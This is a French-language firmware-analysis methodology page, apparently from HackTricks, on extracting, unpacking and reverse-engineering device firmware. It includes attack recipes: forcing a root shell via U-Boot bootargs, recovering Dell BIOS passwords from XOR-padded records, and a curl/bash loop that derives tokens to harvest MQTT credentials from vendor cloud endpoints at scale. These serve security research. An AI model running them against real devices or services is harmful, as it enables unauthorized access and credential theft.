# <span class="translation-source-anchor" id="firmware-analysis"></span>Analyse du micrologiciel

{{#include ../../banners/hacktricks-training.md}}

Pour l’étape de déchiffrement du micrologiciel dans une chaîne d’accès aux services DDS/RTPS, consultez [le pivot composite Unitree UPK](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access).

## **Introduction**

### <span class="translation-source-anchor" id="related-resources"></span>Ressources connexes

Pour extraire le micrologiciel via des interfaces matérielles accessibles, consultez [Extraction du micrologiciel via une console UART](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) et [Extraction de la mémoire flash SPI](../hardware-hacking/spi.md#dumping-firmware-from-eeproms). Pour effectuer une capture UART reproductible au démarrage, avant l’accès à la console, consultez [Alimentation contrôlée par SCPI et acquisition à l’oscilloscope](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi).

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

Le micrologiciel est un logiciel essentiel qui permet aux appareils de fonctionner correctement en gérant et en facilitant la communication entre les composants matériels et les logiciels avec lesquels les utilisateurs interagissent. Il est stocké dans une mémoire permanente, ce qui permet à l’appareil d’accéder aux instructions essentielles dès sa mise sous tension et de lancer ainsi le système d’exploitation. L’examen et la modification éventuelle du micrologiciel constituent une étape essentielle pour identifier les vulnérabilités de sécurité.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**Collecte d’informations**

La **collecte d’informations** est une première étape essentielle pour comprendre la composition d’un appareil et les technologies qu’il utilise. Elle consiste à recueillir des données sur les éléments suivants :

- L’architecture du processeur et le système d’exploitation qu’il exécute
- Les caractéristiques du chargeur d’amorçage
- La disposition du matériel et les fiches techniques
- Les métriques de la base de code et les emplacements des sources
- Les bibliothèques externes et les types de licence
- L’historique des mises à jour et les certifications réglementaires
- Les schémas d’architecture et de flux
- Les évaluations de sécurité et les vulnérabilités identifiées

À cette fin, les outils de **renseignement en sources ouvertes (OSINT)** sont précieux, tout comme l’analyse de tous les composants logiciels libres disponibles, au moyen de processus d’examen manuels et automatisés. Des outils comme [Coverity Scan](https://scan.coverity.com) et [LGTM de Semmle](https://lgtm.com/#explore) proposent une analyse statique gratuite qui permet de détecter des problèmes potentiels.

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**Obtention du micrologiciel**

Il existe plusieurs façons d’obtenir le micrologiciel, chacune présentant un niveau de complexité différent :

- Directement **auprès de la source** (développeurs, fabricants)
- En le **compilant** à partir des instructions fournies
- **Téléchargement** depuis les sites d’assistance officiels
- Utilisation de requêtes **Google dork** pour trouver des fichiers de micrologiciel hébergés
- Accès direct au **stockage cloud** , avec des outils comme [S3Scanner](https://github.com/sa7mon/S3Scanner)
- Interception des **mises à jour** par des techniques d’interception de type homme du milieu
- **Extraction** depuis l’appareil via des connexions comme **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash) ou **PICit**
- **Écoute** des requêtes de mise à jour dans les communications de l’appareil
- Identification et utilisation des **points de terminaison de mise à jour codés en dur**
- **Extraction** depuis le chargeur d’amorçage ou le réseau
- **Retrait et lecture** de la puce de stockage, en dernier recours, à l’aide d’outils matériels appropriés

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>Journaux UART uniquement : forcer un shell root via l’environnement U-Boot en mémoire flash

Si les entrées RX de l’UART sont ignorées (journaux uniquement), vous pouvez tout de même forcer l’ouverture d’un shell init en **modifiant hors ligne le bloc d’environnement U-Boot** :<sup>[[6]](#references)</sup>

1. Extraire le contenu de la mémoire flash SPI avec une pince SOIC-8 et un programmateur (3,3 V) :
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. Repérez la partition d’environnement U-Boot, modifiez `bootargs` pour y inclure `init=/bin/sh`, puis **recalculez le CRC32 de l’environnement U-Boot** pour le bloc.
3. Reflashez uniquement la partition d’environnement et redémarrez ; un shell devrait apparaître sur l’UART.

Cette méthode est utile sur les appareils embarqués dont le shell du chargeur d’amorçage est désactivé, mais dont la partition d’environnement est accessible en écriture via un accès externe à la mémoire flash.

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>Divulgation de code protégé via une tâche de copie du pare-feu

Certains microcontrôleurs permettent au code d’application non protégé d’appeler une passerelle vers une zone protégée, plutôt que de lire directement la mémoire Flash protégée. Après avoir obtenu l’exécution de code applicatif, examinez chaque tâche de la passerelle comme une primitive distincte de transfert mémoire. Dans le cas du Cypherock X1, la passerelle d’appel du pare-feu STM32L4 acceptait une tâche, un pointeur `data` externe, une longueur et une `address` protégée. Une tâche d’écriture ne rejetait pas un pointeur source `data` pointant vers le code du pare-feu. L’appelant ne pouvait pas lire directement ce code, mais la passerelle pouvait le copier dans un espace de stockage non volatil protégé, accessible à une tâche de lecture autorisée.<sup>[[15]](#references)</sup>

Pour reproduire ce type de divulgation, identifiez une page de stockage protégée inscriptible disposant d’une tâche de lecture correspondante, définissez la source de l’écriture sur des adresses successives du code protégé, puis relisez les octets ainsi copiés. Vérifiez le support de stockage avant de répéter les écritures : dans ce cas, il s’agissait de mémoire Flash, et une page devait être effacée avant d’être réutilisée. Les chercheurs ont utilisé une routine qui effaçait puis restaurait le contenu valide du stockage sécurisé des données, avant de copier le code dans l’espace libre restant plutôt que d’écraser les données du portefeuille. Cela nécessite l’exécution de code sur le MCU et une porte d’appel accessible ; il ne s’agit pas d’un contournement permettant une lecture directe depuis un hôte non authentifié.<sup>[[15]](#references)</sup>

Le code récupéré peut révéler des [lacunes dans la confiance accordée aux mises à jour du micrologiciel et à l’intégrité du démarrage](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>Analyse du micrologiciel

Maintenant que vous **disposez du micrologiciel**, vous devez en extraire des informations pour savoir comment le traiter. Voici différents outils que vous pouvez utiliser :

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

Si ces outils ne révèlent pas grand-chose, vérifiez l’**entropie** de l’image avec `binwalk -E <bin>`. Si elle est faible, il est peu probable qu’elle soit chiffrée. Si elle est élevée, elle est probablement chiffrée (ou compressée d’une manière ou d’une autre).

Vous pouvez également utiliser ces outils pour extraire les **fichiers intégrés au micrologiciel** :


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

Ou [**binvis.io**](https://binvis.io/#/) ([code](https://code.google.com/archive/p/binvis/)) pour examiner le fichier.

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>Éléments graphiques bruts dans la mémoire flash externe

Un vidage SPI externe ne correspond pas nécessairement au micrologiciel exécutable du MCU. Pour une cible Cortex-M, comparez le début de chaque région de code candidate à la carte mémoire du périphérique : une table des vecteurs normale commence par un pointeur de pile SRAM plausible et une adresse de gestionnaire de réinitialisation située en mémoire exécutable. L’absence de table des vecteurs à l’offset zéro ne prouve pas à elle seule que la puce entière ne contient aucun code ; examinez d’autres offsets et l’organisation du démarrage. Si `binwalk` ne détecte aucun conteneur, examinez les octets bruts et faites le lien entre les adresses de lecture de la mémoire flash, extraites d’une [capture SPI décodée](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer), et les actions qui chargent de nouveaux écrans.<sup>[[14]](#references)</sup>

Pour une région contenant des éléments graphiques d’écran, essayez différents formats de pixels et dimensions au lieu de supposer qu’il s’agit de PNG/JPEG. Le périphérique cité utilisait des images **80×160 en RGB565 little-endian** : à deux octets par pixel, une image fait **25 600 octets** (25 Kio), et non 24 kilobits. Une adresse de lecture de la mémoire flash décodée a permis d’identifier l’offset de l’élément graphique de l’écran ; le chercheur a converti une image préparée avec `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`, remplacé dans le vidage d’origine l’élément de même taille, l’a écrit avec `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin`, puis a confirmé que la nouvelle image s’affichait. Cela démontre que les *éléments graphiques externes de l’écran* sont modifiables, et non que le micrologiciel interne du MCU a été extrait ou réécrit. Conservez le vidage d’origine et vérifiez les dimensions, l’ordre des octets, l’offset et la longueur de remplacement avant toute écriture.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>Analyse différentielle de la mémoire flash et stockage de secrets XOR récupérables

Lorsqu’un paramètre du micrologiciel n’a pas de format de stockage documenté, commencez par effectuer plusieurs lectures identiques de la mémoire flash, modifiez **exactement un** paramètre, relisez la puce entière et comparez les offsets. En répétant l’expérience avec des valeurs contrôlées, vous distinguerez le paramètre des compteurs et des métadonnées d’écriture ; des modifications à de nouveaux offsets plutôt qu’en place indiquent un stockage en ajout seulement ou structuré en journal. Conservez les entrées supprimées ou marquées comme obsolètes, car leurs octets de données peuvent rester récupérables.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

Après avoir localisé la région, extrayez les modules du micrologiciel à l’aide d’outils tels que `binwalk` et procédez à la rétro-ingénierie du code d’écriture et de validation dans Ghidra. Dans le code, confirmez les limites des champs, le remplissage, l’indexation des clés et leur dérivation, au lieu de déduire le schéma uniquement à partir des motifs du texte chiffré.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>Récupérer les clés à partir d’un remplissage nul chiffré

Comme décrit dans [Chiffrement basé sur XOR](../../crypto/symmetric/#xor-based-encryption), un texte en clair connu révèle les octets de flot de clés aux mêmes décalages. Un champ de taille fixe est particulièrement exposé lorsque son remplissage par des zéros couvre tous les indices d’une clé XOR répétée : le remplissage chiffré révèle directement ces octets de clé, car `0x00 XOR key_byte = key_byte`. Si tous les indices de la clé sont couverts, reconstituez la clé à partir de la fin du texte chiffré et déchiffrez les octets renseignés.<sup>[[12]](#references)</sup>

Le format vulnérable de mot de passe BIOS DVAR de Dell en est un exemple concret : l’octet `0` d’un champ de 32 octets est en clair, tandis que les octets `1..31` utilisent une clé répétée de 20 octets.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

Pour une longueur de mot de passe `L`, les positions `L..31` étaient à zéro avant le XOR. Lorsque `L <= 12`, ces positions couvrent tous les indices de la clé, ce qui permet de récupérer la clé complète et le mot de passe sans force brute :<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>Récupérer les clés à partir des enregistrements historiques

N’analysez pas chaque enregistrement indépendamment. La clé DVAR est dérivée approximativement comme suit : `modified_md5(device_seed || variable_GUID || password[0])` : la valeur initiale de l’appareil et le GUID sont fixes, et le seul élément dépendant du mot de passe est le premier octet en clair. Cela donne au maximum 256 clés par appareil et signifie que les enregistrements commençant par le même octet partagent une clé. Regroupez les enregistrements actifs et supprimés selon cet octet ; un court enregistrement historique peut révéler la clé complète grâce au remplissage et permettre de déchiffrer un enregistrement actuel plus long dont le remplissage ne suffit pas à lui seul. La rotation des mots de passe peut donc accroître l’exposition lorsque les anciens textes chiffrés sont marqués comme supprimés plutôt qu’effacés.<sup>[[12]](#references)</sup>

L’outil [`dellpwn`](https://github.com/R3n5k1/dellpwn) localise les données DVAR, valide les enregistrements candidats, récupère les mots de passe et peut afficher les octets bruts stockés/de la clé. Compilez-le à partir d’un clone et analysez une image flash vérifiée comme suit :<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

Pour les analyseurs personnalisés, éliminez les faux positifs à l’aide de la structure des enregistrements, de contraintes sur les caractères imprimables, de vérifications du remplissage par des zéros, de l’entropie de la clé et de sa cohérence lorsqu’elle se répète. Si des vidages répétés montrent des inversions de bits éparses à chaque écriture, énumérez les masques observés et classez les corrections selon ces contraintes, mais signalez les caractères ambigus au lieu de présenter un résultat heuristique comme une récupération exacte.<sup>[[12]](#references)</sup>

Les vérificateurs de mots de passe devraient stocker un hachage unidirectionnel salé et itéré plutôt qu’un texte chiffré réversible, et les systèmes de stockage à journalisation structurée devraient supprimer de manière sécurisée les données secrètes remplacées.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>Récupérer le système de fichiers

Avec les outils commentés précédemment, comme `binwalk -ev <bin>`, vous devriez avoir pu **extraire le système de fichiers**.\
Binwalk l’extrait généralement dans un **dossier portant le nom du type de système de fichiers**, qui est habituellement l’un des suivants : squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs.

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>Extraction manuelle du système de fichiers

Parfois, binwalk **ne possède pas la signature correspondant à l’octet magique du système de fichiers**. Dans ce cas, utilisez binwalk pour **trouver le décalage du système de fichiers et extraire le système de fichiers compressé** du binaire, puis **extrayez manuellement** le système de fichiers selon son type en suivant les étapes ci-dessous.

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

Exécutez la **commande dd** suivante pour extraire le système de fichiers Squashfs.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

Vous pouvez également exécuter la commande suivante.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- Pour squashfs (utilisé dans l’exemple ci-dessus)

`$ unsquashfs dir.squashfs`

Les fichiers se trouveront ensuite dans le répertoire « `squashfs-root` ».

- Fichiers d’archive CPIO

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- Pour les systèmes de fichiers jffs2

`$ jefferson rootfsfile.jffs2`

- Pour les systèmes de fichiers ubifs avec mémoire flash NAND

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>Reconditionner un rootfs SquashFS à l’intérieur d’une image flash brute

Pour modifier un système de fichiers racine SquashFS dans un dump flash brut, relevez le début et la longueur de la partition dans la table de partitions de la cible, puis extrayez uniquement cette région. Dans le dump documenté du Contra Pocket Player de 128 Mio, le rootfs commence au LBA 32768 et couvre 133120 secteurs de 512 octets (65 Mio). Reconstruisez-le avec la compression gzip d’origine et une taille de bloc de 131072 octets. Vérifiez que le résultat tient dans la partition avant de l’écrire dans une copie du dump complet. L’écriture finale avec RockUSB dépend de l’appareil ; cette procédure ne contourne pas les vérifications de signature du micrologiciel sur les autres appareils.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

Utilisez un système de fichiers sensible à la casse pour l’extraction et le reconditionnement. Ce rootfs contient les liens symboliques `libMali.so` et `libmali.so`. Sur un volume macOS insensible à la casse, `unsquashfs` ne peut pas créer les deux ; le lien manquant peut empêcher RetroArch de se lancer après la réécriture de l’image. Vérifiez que les deux liens ont été conservés lors de l’extraction avant de reconstruire l’image.<sup>[[20]](#references)</sup>

Pour comprendre l’interprétation de la table de partitions, consultez [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table). Pour en savoir plus sur la vérification des signatures, consultez [l’intégrité du micrologiciel](firmware-integrity.md).

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>Reconstruire des systèmes de fichiers racine embarqués répartis sur plusieurs segments

Si un dump brut d’eMMC/SSD contient un en-tête de système de fichiers valide, mais que ses décalages de métadonnées dépassent les limites de la partition nominale, ne le classez pas immédiatement comme corrompu. Le code de démarrage embarqué peut assembler le véritable périphérique racine à partir de plusieurs plages physiques avec Device Mapper. Ainsi, l’extraction d’une seule partition GPT ne produit que le premier segment.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>Examiner l’image complète du support

Vérifiez d’abord que l’acquisition est terminée, que la taille est stable et qu’aucun processus n’écrit encore dans l’image. Si le nom de fichier encode une adresse de début et de fin, comparez cette plage au nombre réel d’octets. Récupérez la GPT en lecture seule et n’attachez que la plage requise ; n’exécutez **pas** `vgchange -ay` sur un volume physique non fiable depuis le poste de travail, car des conflits entre groupes de volumes et des écritures involontaires sont possibles.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

Préférez une machine virtuelle jetable si la logique d’initialisation d’origine ou une pile LVM doit accéder à l’image entière. Les anciens journaux de démarrage d’une partition de démarrage standard sont particulièrement utiles : le chargeur d’amorçage peut y avoir consigné les décalages du conteneur propriétaire, les longueurs des composants, la sélection de l’emplacement, les règles d’alignement et la vérification des signatures. Utilisez ces valeurs pour extraire une ligne de commande, un noyau ou un initramfs intégré, puis validez chaque résultat séparément avec `file`, les octets magiques et `binwalk` ; lire jusqu’à la fin du conteneur peut ajouter accidentellement un initrd, un objet ACPI, ou une signature au noyau.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>Récupérer la carte des blocs au démarrage

Extrayez l’initramfs du noyau et rétro-ingénieriez son `/init` ainsi que les éventuelles bibliothèques de stockage. Dans [Outils de rétro-ingénierie et méthodes de base](../../reversing/reversing-tools-basic-methods/), suivez les références des chaînes `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64` et des chemins de partition ; remontez ensuite le code qui sélectionne l’emplacement A/B actif et construit la table. Voici des points de départ utiles dans radare2 : `r2 -A init`, `afl`, `pdf @ main` et `pdf @ fcn.xxxxx`.<sup>[[9]](#references)</sup>

La cible linéaire mappe des plages consécutives d’un périphérique virtuel sur des plages d’un ou de plusieurs périphériques de stockage sous-jacents. Une table récupérée à deux segments a couramment la forme suivante (toutes les positions et longueurs sont exprimées en secteurs de 512 octets) :<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

Reproduisez exactement les calculs du code machine, notamment la largeur des entiers, les décalages et les conversions d’unités. Par exemple, l’expression suivante arrondit une taille en octets à la baisse à une frontière de 4 Kio, puis la convertit en secteurs de 512 octets ; la remplacer par `p4_bytes // 512` décale la fin sélectionnée de `p4_bytes % 4096` dès que la partition n’est pas alignée sur une page.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

Reconstituez une image d’analyse plate en copiant les plages dans l’ordre de la table, par blocs de taille limitée, plutôt qu’en chargeant le dump complet du support en mémoire. Cela évite également de créer des périphériques mapper sur l’hôte. Consignez séparément les décalages dérivés de la GPT, les nombres de secteurs inversés et la longueur du fichier de sortie, puis vérifiez-les par assertion.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>Distinguer une corruption d’une erreur de reconstruction constante

Pour SquashFS, vérifiez la signature `hsqs` et décodez le champ little-endian de 64 bits `bytes_used` à l’octet 40 du superbloc avant d’exécuter `unsquashfs`. Si l’extraction échoue dans plusieurs structures sans rapport entre elles, recherchez dans une large fenêtre autour des positions attendues et exigez des candidats présentant de solides caractéristiques structurelles : un bloc de métadonnées décompressible, plusieurs entrées de répertoire valides consécutives, des champs d’inode plausibles, un inode racine cohérent avec le nombre d’inodes, ou une structure de métadonnées d’intégrité valide. Une seule correspondance magique ne suffit pas.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

Lorsque le même delta signé rend valides des structures indépendantes — par exemple les métadonnées d’un répertoire et un enregistrement verity — la cause probable est une erreur systématique de début de segment plutôt que des octets manquants. Revenez au calcul inversé et recherchez les restes supprimés, les problèmes de signe, les dépassements ou les arrondis aux secteurs/pages avant de tenter de récupérer des éléments orphelins ou de modifier les métadonnées du système de fichiers.<sup>[[9]](#references)</sup>

Enfin, distinguez les périmètres de protection : les volumes LUKS scellés par le TPM protègent la confidentialité des données, tandis qu’un mappage dm-verity signé protège l’intégrité du système de fichiers racine. Un TPM logiciel ne permet pas de récupérer une clé scellée sur le TPM physique d’origine, et le démarrage d’un SquashFS modifié au moyen d’un init réservé à la recherche qui omet la vérification verity ne falsifie pas sa signature et ne contourne pas dm-verity.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>Analyse du micrologiciel

Une fois le micrologiciel obtenu, il est essentiel de l’examiner pour comprendre sa structure et ses vulnérabilités potentielles. Ce processus fait appel à divers outils pour analyser l’image du micrologiciel et en extraire des données utiles.

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>Outils d’analyse initiale

Pour découvrir d’autres outils et ressources de lecture consacrés à l’analyse des micrologiciels, consultez la [section des micrologiciels dans Outils et ressources tiers](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware).

Un ensemble de commandes est fourni pour l’inspection initiale du fichier binaire (désigné par `<bin>`). Ces commandes permettent d’identifier les types de fichiers, d’extraire des chaînes, d’analyser les données binaires et de comprendre les détails des partitions et du système de fichiers :

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

Pour évaluer le chiffrement de l’image, on vérifie son **entropie** avec `binwalk -E <bin>`. Une faible entropie indique probablement l’absence de chiffrement, tandis qu’une entropie élevée peut signaler un chiffrement ou une compression.

Pour extraire les **fichiers intégrés**, il est recommandé d’utiliser des outils et ressources comme la documentation **file-data-carving-recovery-tools** et **binvis.io** pour inspecter les fichiers.

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>Extraction du système de fichiers

Avec `binwalk -ev <bin>`, on peut généralement extraire le système de fichiers, souvent dans un répertoire portant le nom de son type (p. ex., squashfs, ubifs). Cependant, lorsque **binwalk** ne reconnaît pas le type de système de fichiers parce que les octets magiques sont absents, une extraction manuelle est nécessaire. Il faut alors utiliser `binwalk` pour localiser le décalage du système de fichiers, puis la commande `dd` pour en extraire les données :

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

Ensuite, selon le type de système de fichiers (p. ex., squashfs, cpio, jffs2, ubifs), différentes commandes sont utilisées pour en extraire manuellement le contenu.

### <span class="translation-source-anchor" id="filesystem-analysis"></span>Analyse du système de fichiers

Une fois le système de fichiers extrait, la recherche de failles de sécurité commence. On examine les démons réseau vulnérables, les identifiants codés en dur, les points de terminaison d’API, les fonctionnalités des serveurs de mise à jour, le code non compilé, les scripts de démarrage et les binaires compilés en vue d’une analyse hors ligne.

Les **emplacements clés** et les **éléments** à examiner comprennent :

- **etc/shadow** et **etc/passwd** pour les identifiants des utilisateurs
- Les certificats et clés SSL dans **etc/ssl**
- Les fichiers de configuration et les scripts susceptibles de présenter des vulnérabilités
- Les binaires intégrés à analyser plus en détail
- Serveurs web et binaires courants des appareils IoT

Plusieurs outils permettent de repérer les informations sensibles et les vulnérabilités dans le système de fichiers :

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) et [**Firmwalker**](https://github.com/craigz28/firmwalker) pour rechercher des informations sensibles
- [**The Firmware Analysis and Comparison Tool (FACT)**](https://github.com/fkie-cad/FACT_core) pour une analyse complète du micrologiciel
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), et [**EMBA**](https://github.com/e-m-b-a/emba) pour l’analyse statique et dynamique

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>Contrôles de sécurité des binaires compilés

Le code source et les binaires compilés présents dans le système de fichiers doivent être examinés à la recherche de vulnérabilités. Des outils tels que **checksec.sh** pour les binaires Unix et **PESecurity** pour les binaires Windows permettent d’identifier les binaires non protégés susceptibles d’être exploités.

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>Récupération de la configuration cloud et des identifiants MQTT à l’aide de jetons d’URL dérivés

De nombreuses passerelles IoT récupèrent la configuration propre à chaque appareil depuis un point de terminaison cloud qui ressemble à :<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

Lors de l’analyse du micrologiciel, vous pouvez découvrir que `<token>` est dérivé localement de l’identifiant de l’appareil à l’aide d’un secret codé en dur, par exemple :

- token = MD5( deviceId || STATIC_KEY ) et représenté en hexadécimal majuscule

Cette conception permet à quiconque connaissant un deviceId et le STATIC_KEY de reconstruire l’URL et de récupérer la configuration cloud, révélant souvent des identifiants MQTT en texte brut et des préfixes de topics.

Flux de travail pratique :

1) Extraire le deviceId des journaux de démarrage UART

- Connectez un adaptateur UART 3,3 V (TX/RX/GND) et capturez les journaux :

```bash
picocom -b 115200 /dev/ttyUSB0
```

- Repérez les lignes qui affichent le modèle d’URL de configuration cloud et l’adresse du broker, par exemple :

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) Récupérer le STATIC_KEY et l’algorithme du jeton à partir du micrologiciel

- Chargez les binaires dans Ghidra/radare2 et recherchez le chemin de configuration ("/pf/") ou l’utilisation de MD5.
- Confirmez l’algorithme (par ex., MD5(deviceId||STATIC_KEY)).
- Dérivez le jeton dans Bash et convertissez le condensat en majuscules :

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) Récupérer la configuration cloud et les identifiants MQTT

- Composez l’URL et récupérez le JSON avec curl ; analysez-le avec jq pour extraire les secrets :

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) Exploiter MQTT en texte brut et des ACL de topics faibles (le cas échéant)

- Utilisez les identifiants récupérés pour vous abonner aux sujets de maintenance et rechercher des événements sensibles :

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) Énumérer les identifiants d’appareils prévisibles (à grande échelle, avec autorisation)

- De nombreux écosystèmes intègrent des octets OUI/produit/type du fournisseur, suivis d’un suffixe séquentiel.
- Vous pouvez parcourir les identifiants candidats, générer des jetons et récupérer les configurations par programmation :

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

Remarques
- Obtenez toujours une autorisation explicite avant toute tentative d’énumération à grande échelle.
- Dans la mesure du possible, privilégiez l’émulation ou l’analyse statique pour récupérer les secrets sans modifier le matériel cible.


